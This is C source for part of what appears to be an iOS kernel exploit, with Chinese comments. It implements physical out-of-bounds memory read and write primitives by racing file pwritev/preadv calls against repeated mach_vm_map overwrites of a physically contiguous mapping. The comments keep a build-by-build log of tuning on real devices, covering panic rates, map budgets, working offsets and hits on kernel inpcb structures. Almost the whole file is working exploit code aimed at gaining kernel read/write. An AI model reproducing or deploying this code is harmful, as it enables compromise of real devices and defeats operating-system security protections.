#include "phys_oob.h"

#include <string.h>
#include <sys/uio.h>
#include <time.h>
#include <unistd.h>

#include "surface.h"

/* 单次 OOB 恢复映射的连续失败阈值：超过就认为地址空间已不可用 */
#define OOB_MAP_FAIL_LIMIT 3
/* with_retry 的最大轮数（原来是无限） */
#define OOB_RETRY_LIMIT 3

static _Atomic int g_oob_map_fail = 0;
/* BUILD 52：入口短路只打印一次，避免 4096 页扫描把日志刷爆（读/写各一个） */
static _Atomic int g_gate_short_read_logged = 0;
static _Atomic int g_gate_short_write_logged = 0;

/*
 * BUILD 53 —— 单轮 map 预算。
 *
 * 5 次真机测试（BUILD 52）暴露出来的事实：
 *   · gate 已修好（5/5 都有 give_up 0->0 / free_ready=1）
 *   · 3/5 扫到了 inpcb，1/5 进入 corrupt
 *   · 5/5 最终都 panic 重启（pmap_enter_options pa 非法）
 *
 * panic 与「map 次数」强相关：每一次 mach_vm_map(VM_FLAGS_FIXED|OVERWRITE)
 * 都在动 pc_address 的 PTE，都可能把一张已被回收的 vm_page 重新 pmap_enter 进来。
 * 现在一轮最多扫 4096 页 × (最坏 100 次/页) = 40 万次 map，暴露面太大。
 *
 * 本版给单轮加一个硬预算：主线程 map 次数到 OOB_MAP_BUDGET 就停。
 * 真机日志显示命中都发生在 search mapping 的前几页（v2: pcb_start_offset 0xc00，
 * v3/v4: 0x0），20000 次足够覆盖几百页，把单轮 panic 暴露降一个数量级。
 */
/*
 * BUILD 55：100000 -> 200000。
 *
 * BUILD 54 三次真机（10 万次预算）：
 *   已扫 296 / 316 / 296 页（约 5MB，占 64MB 的 7.3%）
 *   成功读 33 / 86 / 33 次，0/3 命中，0/3 崩
 *   highiest_success_idx 425~487 -> 每页上限 525~587 次
 *
 * 覆盖率与预算近似线性：10 万次 = 300 页。要覆盖 4096 页（64MB）需要
 * 约 136 万次 map —— 那就是 BUILD 52 无限预算下 5/5 panic 的量级。
 * 所以本版只翻一倍（600 页 / 14.6%），保持 3/3 不崩的安全余量，
 * 继续观察命中位置。若 20 万次仍 0 命中，则说明瓶颈是 23% 的窗口覆盖率
 * （oob_size=0xf00 vs step=0x4000），不再是预算问题。
 */
/*
 * BUILD 56 起预算保持 200000：三次实测已扫 487/671/552 页（12~16%），
 * 瓶颈已确认不是预算，而是窗口覆盖率 —— oob_size 已在 poc.c 提到 0x3f00。
 */
#define OOB_MAP_BUDGET 200000ULL
static _Atomic uint64_t g_oob_map_used = 0;

/* 返回 false = 预算耗尽，调用方必须停止本轮 */
static bool oob_map_budget_take(void) {
    uint64_t n = atomic_fetch_add_explicit(&g_oob_map_used, 1, memory_order_relaxed) + 1;
    if (n > OOB_MAP_BUDGET) {
        atomic_store_explicit(&g_ctx.shared->give_up, 1, memory_order_release);
        LOG_ERR("oob: map 预算耗尽（已用 %llu / 上限 %llu），停止本轮扫描",
                (unsigned long long)n, (unsigned long long)OOB_MAP_BUDGET);
        return false;
    }
    return true;
}

/*
 * BUILD 52 —— gate（give_up / map_fail）复位。
 *
 * 为什么需要它（卡点 A 的根因）：
 *   give_up 一旦被置 1，physical_oob_read_mo / physical_oob_write_mo 的入口
 *   就 `return KERN_FAILURE`，而且这个分支【不打任何日志】。
 *   BUILD 51 的真机日志里：
 *       [krw] corrupt try 0/2
 *       [err] corrupt: 第 0 次写失败，放弃本页
 *   两行之间没有 "physical_oob_write_mo: 看门狗超时 / race_sync 未归零 /
 *   mach_vm_map 失败" 中的任何一条 —— 说明不是函数体内失败，而是入口短路。
 *   入口只有两个条件：!KRW_ALIVE() 与 give_up；OOB 阶段没有任何 KRW_FAIL()
 *   调用点，g_krw_dead 必为 0，所以唯一可能就是 give_up = 1。
 *
 *   give_up 是 free 线程「连续 3 次 mach_vm_map 失败」置的（瞬时抖动），
 *   但旧实现把它当成进程级死刑且永不复位。本函数在 pe_v1 每轮开始前清零，
 *   把它的影响限制在「本轮」。
 */
void physical_oob_gate_reset(const char* who) {
    if (g_ctx.shared == NULL) {
        return;
    }
    int old_gu = atomic_exchange_explicit(&g_ctx.shared->give_up, 0, memory_order_acq_rel);
    int old_fail = atomic_exchange_explicit(&g_oob_map_fail, 0, memory_order_acq_rel);
    atomic_store_explicit(&g_gate_short_read_logged, 0, memory_order_release);
    atomic_store_explicit(&g_gate_short_write_logged, 0, memory_order_release);
    uint64_t used = atomic_exchange_explicit(&g_oob_map_used, 0, memory_order_acq_rel);
    int ready = atomic_load_explicit(&g_ctx.shared->free_ready, memory_order_acquire);
    LOG_K("gate reset(%s): give_up %d->0  map_fail %d->0  free_ready=%d  krw_dead=%d  free_fail_count=%llu  map_used=%llu/%llu",
          (who != NULL) ? who : "-", old_gu, old_fail, ready, KRW_ALIVE() ? 0 : 1,
          (unsigned long long)atomic_load_explicit(&g_ctx.shared->fail_count, memory_order_relaxed),
          (unsigned long long)used, (unsigned long long)OOB_MAP_BUDGET);
}

/*
 * 在 PurpleGfxMem 里建立物理连续映射。
 * 失败返回错误码（原实现会 while(1) 卡死）。
 */
kern_return_t initialize_physical_read_write(mach_vm_size_t contiguous_mapping_size) {
    g_ctx.pc_size = contiguous_mapping_size;
    kern_return_t kr = create_physically_contiguous_mapping(&g_ctx.pc_object, &g_ctx.pc_address, g_ctx.pc_size);
    if (kr != KERN_SUCCESS) {
        LOG_ERR("create_physically_contiguous_mapping: %s (%d)", mach_error_string(kr), kr);
        KRW_FAIL(kr);
        return kr;
    }

    LOG("pc_object: %#x", g_ctx.pc_object);
    LOG("pc_address: %#llx", g_ctx.pc_address);

    memset_pattern8((void*)g_ctx.pc_address, &g_ctx.random_marker, g_ctx.pc_size);

    g_ctx.free_target = g_ctx.pc_address;
    g_ctx.free_target_size = g_ctx.pc_size;

    atomic_store_explicit(&g_ctx.shared->free_target_sync, g_ctx.free_target, memory_order_seq_cst);
    atomic_store_explicit(&g_ctx.shared->free_target_size_sync, g_ctx.free_target_size, memory_order_seq_cst);
    atomic_store_explicit(&g_ctx.shared->free_thread_start, 1, memory_order_seq_cst);
    atomic_store_explicit(&g_ctx.shared->go_sync, 1, memory_order_seq_cst);
    return KERN_SUCCESS;
}

kern_return_t physical_oob_read_mo(mach_port_t mo, mach_vm_offset_t mo_offset,
                                   uint64_t size, uint64_t offset, uint8_t* buffer) {
    if (!KRW_ALIVE()) {
        if (atomic_exchange_explicit(&g_gate_short_read_logged, 1, memory_order_acq_rel) == 0) {
            LOG_ERR("physical_oob_read_mo: 入口短路 KRW_ALIVE=0（g_krw_dead 已置位）");
        }
        return KERN_FAILURE;
    }
    /* free_thread 已宣告放弃：不再发新的竞态请求，直接让上层走降级 */
    if (atomic_load_explicit(&g_ctx.shared->give_up, memory_order_acquire)) {
        if (atomic_exchange_explicit(&g_gate_short_read_logged, 1, memory_order_acq_rel) == 0) {
            LOG_ERR("physical_oob_read_mo: 入口短路 give_up=1（free_ready=%d fail_count=%llu）→ 等下一轮 gate reset",
                    atomic_load_explicit(&g_ctx.shared->free_ready, memory_order_acquire),
                    (unsigned long long)atomic_load_explicit(&g_ctx.shared->fail_count, memory_order_relaxed));
        }
        return KERN_FAILURE;
    }

    atomic_store_explicit(&g_ctx.shared->target_object_sync, mo, memory_order_seq_cst);
    atomic_store_explicit(&g_ctx.shared->target_object_offset_sync, mo_offset, memory_order_seq_cst);

    /*
     * BUILD 60 · STABLE BASELINE —— iov 回到 BUILD 55 的形态。
     *
     * 下面这四行是 11 次真机 0 崩的安全点，不要改：
     *   iov_base = pc_address + 0x3f00  → 写文件时跨越 0x4000 这条 cluster 边界，
     *                                     竞态就靠这条边界触发（BUILD 59 offset=0x100
     *                                     把 base 挪到 0x4000 后，2001 页 0 次成功读）
     *   iov_len  = offset + size        → 0x100 + 0xf00 = 0x1000
     *   oob_offset = 0x100              → 固定
     *   oob_size   = 0xf00              → 固定
     *
     * 已证明不可行的方向（详见 BUILD56~59 说明）：
     *   oob_size 0x1700 -> 3/3 panic；0x3f00 -> 4/4 panic
     *   oob_offset 轮换 + 拉长 iov -> 4/4 panic（写量随 offset 增长）
     *   oob_offset 轮换 + 平移 iov -> 竞态失效（写不跨 cluster 边界）
     */
    g_ctx.iov.iov_base = (void*)(g_ctx.pc_address + 0x3f00);
    g_ctx.iov.iov_len = offset + size;

    memcpy(buffer, &g_ctx.random_marker, sizeof(uint64_t));
    memcpy((void*)(g_ctx.pc_address + 0x3f00 + offset), &g_ctx.random_marker, sizeof(uint64_t));

    bool read_race_succeeded = false;
    ssize_t w = 0;

    for (uint64_t try_idx = 0; try_idx < (g_ctx.highiest_success_idx + 100); try_idx++) {
        if (!KRW_ALIVE()) {
            break;
        }
        atomic_store_explicit(&g_ctx.shared->race_sync, 1, memory_order_seq_cst);
        w = pwritev(g_ctx.read_fd, &g_ctx.iov, 1, 0x3f00);
        /* 等 free_thread 把映射改掉；如果它死了，race_sync 不会归零，这里必须有超时 */
        int wait_spins = 0;
        while (atomic_load_explicit(&g_ctx.shared->race_sync, memory_order_seq_cst) == 1) {
            if (!KRW_ALIVE()) {
                break;
            }
            if (++wait_spins > 20000) {
                LOG_ERR("physical_oob_read_mo: race_sync 未归零，free_thread 疑似已退出");
                atomic_store_explicit(&g_ctx.shared->race_sync, 0, memory_order_seq_cst);
                atomic_store_explicit(&g_ctx.shared->give_up, 1, memory_order_release);
                return KERN_FAILURE;
            }
            sched_yield();
        }

        /* BUILD 53：每一次 FIXED|OVERWRITE 都是 panic 暴露面，先过预算 */
        if (!oob_map_budget_take()) {
            atomic_store_explicit(&g_ctx.shared->target_object_sync, 0, memory_order_seq_cst);
            return KERN_FAILURE;
        }

        mach_vm_address_t map_addr = g_ctx.pc_address;
        kern_return_t kr =
            mach_vm_map(mach_task_self(), &map_addr, g_ctx.pc_size, 0,
                        VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, g_ctx.pc_object, 0, false,
                        VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
        if (kr != KERN_SUCCESS) {
            LOG_ERR("physical_oob_read_mo: mach_vm_map: %s (%d)", mach_error_string(kr), kr);
            int fails = atomic_fetch_add_explicit(&g_oob_map_fail, 1, memory_order_seq_cst) + 1;
            atomic_store_explicit(&g_ctx.shared->last_kr, (uint64_t)kr, memory_order_seq_cst);
            atomic_fetch_add_explicit(&g_ctx.shared->fail_count, 1, memory_order_seq_cst);
            if (fails >= OOB_MAP_FAIL_LIMIT) {
                LOG_ERR("physical_oob_read_mo: 连续 %d 次映射失败，放弃物理 OOB 路径", fails);
                atomic_store_explicit(&g_ctx.shared->give_up, 1, memory_order_release);
                KRW_FAIL(kr);
                return kr;
            }
            return kr;
        }
        atomic_store_explicit(&g_oob_map_fail, 0, memory_order_seq_cst);

        if (w == -1) {
            pread(g_ctx.read_fd, buffer, size, 0x3f00 + offset);
            uint64_t marker = 0;
            memcpy(&marker, buffer, sizeof(marker));
            if (marker != g_ctx.random_marker) {
                read_race_succeeded = true;
                g_ctx.success_read_count += 1;
                if (try_idx > g_ctx.highiest_success_idx) {
                    g_ctx.highiest_success_idx = try_idx;
                }
                break;
            }
            usleep(1);
        }

        if (try_idx == 500) {
            break;
        }
    }
    atomic_store_explicit(&g_ctx.shared->target_object_sync, 0, memory_order_seq_cst);
    return read_race_succeeded ? KERN_SUCCESS : KERN_FAILURE;
}

/*
 * 原来这里是 while(true) 无限重试。现在限制轮数，超限返回错误，
 * 让上层（pe_v1）决定是重来一轮还是整体降级。
 */
kern_return_t physical_oob_read_mo_with_retry(mach_port_t memory_object,
                                              mach_vm_offset_t seeking_offset,
                                              uint64_t oob_size, uint64_t oob_offset,
                                              uint8_t* read_buffer) {
    for (int attempt = 0; attempt < OOB_RETRY_LIMIT; attempt++) {
        if (!KRW_ALIVE()) {
            return KERN_FAILURE;
        }
        if (atomic_load_explicit(&g_ctx.shared->give_up, memory_order_acquire)) {
            return KERN_FAILURE;
        }
        kern_return_t kr = physical_oob_read_mo(memory_object, seeking_offset,
                                                oob_size, oob_offset, read_buffer);
        if (kr == KERN_SUCCESS) {
            return KERN_SUCCESS;
        }
    }
    return KERN_FAILURE;
}

kern_return_t physical_oob_write_mo(mach_port_t mo, mach_vm_offset_t mo_offset,
                                    uint64_t size, uint64_t offset, uint8_t* buffer) {
    if (!KRW_ALIVE()) {
        if (atomic_exchange_explicit(&g_gate_short_write_logged, 1, memory_order_acq_rel) == 0) {
            LOG_ERR("physical_oob_write_mo: 入口短路 KRW_ALIVE=0（g_krw_dead 已置位）");
        }
        return KERN_FAILURE;
    }
    if (atomic_load_explicit(&g_ctx.shared->give_up, memory_order_acquire)) {
        /*
         * BUILD 52：这一行是卡点 A 的「验尸报告」。
         * BUILD 51 在这里静默 return，导致日志只能看到「第 0 次写失败」，
         * 无法区分是竞态失败还是 gate 短路。现在一眼可见。
         */
        if (atomic_exchange_explicit(&g_gate_short_write_logged, 1, memory_order_acq_rel) == 0) {
            LOG_ERR("physical_oob_write_mo: 入口短路 give_up=1（free_ready=%d fail_count=%llu）→ 写原语被跳过",
                    atomic_load_explicit(&g_ctx.shared->free_ready, memory_order_acquire),
                    (unsigned long long)atomic_load_explicit(&g_ctx.shared->fail_count, memory_order_relaxed));
        }
        return KERN_FAILURE;
    }

    atomic_store_explicit(&g_ctx.shared->target_object_sync, mo, memory_order_seq_cst);
    atomic_store_explicit(&g_ctx.shared->target_object_offset_sync, mo_offset, memory_order_seq_cst);

    /* BUILD 60 · STABLE：与读原语一致，回到 BUILD 55 的固定 iov 形态 */
    g_ctx.iov.iov_base = (void*)(g_ctx.pc_address + 0x3f00);
    g_ctx.iov.iov_len = offset + size;
    pwrite(g_ctx.write_fd, buffer, size, 0x3f00 + offset);

    int write_map_fails = 0;
    /* 看门狗：整个写原语最多 2 秒，超时返回错误而不是卡死 */
    struct timespec wd_t0, wd_now;
    clock_gettime(CLOCK_MONOTONIC, &wd_t0);
    for (uint64_t try_idx = 0; try_idx < 20; try_idx++) {
        if (!KRW_ALIVE()) {
            return KERN_FAILURE;
        }
        clock_gettime(CLOCK_MONOTONIC, &wd_now);
        if ((wd_now.tv_sec - wd_t0.tv_sec) >= 2) {
            LOG_ERR("physical_oob_write_mo: 看门狗超时 2s（try %llu/%d），放弃写入",
                    (unsigned long long)try_idx, 20);
            atomic_store_explicit(&g_ctx.shared->target_object_sync, 0, memory_order_seq_cst);
            return KERN_FAILURE;
        }
        atomic_store_explicit(&g_ctx.shared->race_sync, 1, memory_order_seq_cst);
        preadv(g_ctx.write_fd, &g_ctx.iov, 1, 0x3f00);

        int wait_spins = 0;
        while (atomic_load_explicit(&g_ctx.shared->race_sync, memory_order_seq_cst) == 1) {
            if (!KRW_ALIVE()) {
                break;
            }
            if (++wait_spins > 20000) {
                atomic_store_explicit(&g_ctx.shared->race_sync, 0, memory_order_seq_cst);
                LOG_ERR("physical_oob_write_mo: race_sync 未归零");
                return KERN_FAILURE;
            }
            sched_yield();
        }

        /* BUILD 53：写原语的 20 轮 map 同样计入预算，超了就本轮作废 */
        if (!oob_map_budget_take()) {
            atomic_store_explicit(&g_ctx.shared->target_object_sync, 0, memory_order_seq_cst);
            return KERN_FAILURE;
        }

        mach_vm_address_t map_addr = g_ctx.pc_address;
        kern_return_t kr =
            mach_vm_map(mach_task_self(), &map_addr, g_ctx.pc_size, 0,
                        VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, g_ctx.pc_object, 0, false,
                        VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
        if (kr != KERN_SUCCESS) {
            LOG_ERR("physical_oob_write_mo: mach_vm_map: %s (%d) 第 %d 次",
                    mach_error_string(kr), kr, write_map_fails + 1);
            write_map_fails++;
            atomic_store_explicit(&g_ctx.shared->last_kr, (uint64_t)kr, memory_order_seq_cst);
            atomic_fetch_add_explicit(&g_ctx.shared->fail_count, 1, memory_order_seq_cst);
            /* 连续失败到阈值才放弃这一轮，不因为一次抖动就整体停摆 */
            if (write_map_fails >= OOB_MAP_FAIL_LIMIT) {
                return kr;
            }
            continue;
        }
        write_map_fails = 0;
    }

    atomic_store_explicit(&g_ctx.shared->target_object_sync, 0, memory_order_seq_cst);
    /*
     * BUILD 52：写原语真正跑完（20 轮 map 全部提交）才走到这里。
     * 上一版这条路径完全静默，无法区分「写了 20 轮」和「一次都没写」。
     * 这行在竞态窗口之外打印，不影响 OOB 时序。
     */
    LOG_K("physical_oob_write_mo: 完成 20 轮 map（本页写窗口已提交，map_fails=%d）", write_map_fails);
    return KERN_SUCCESS;
}
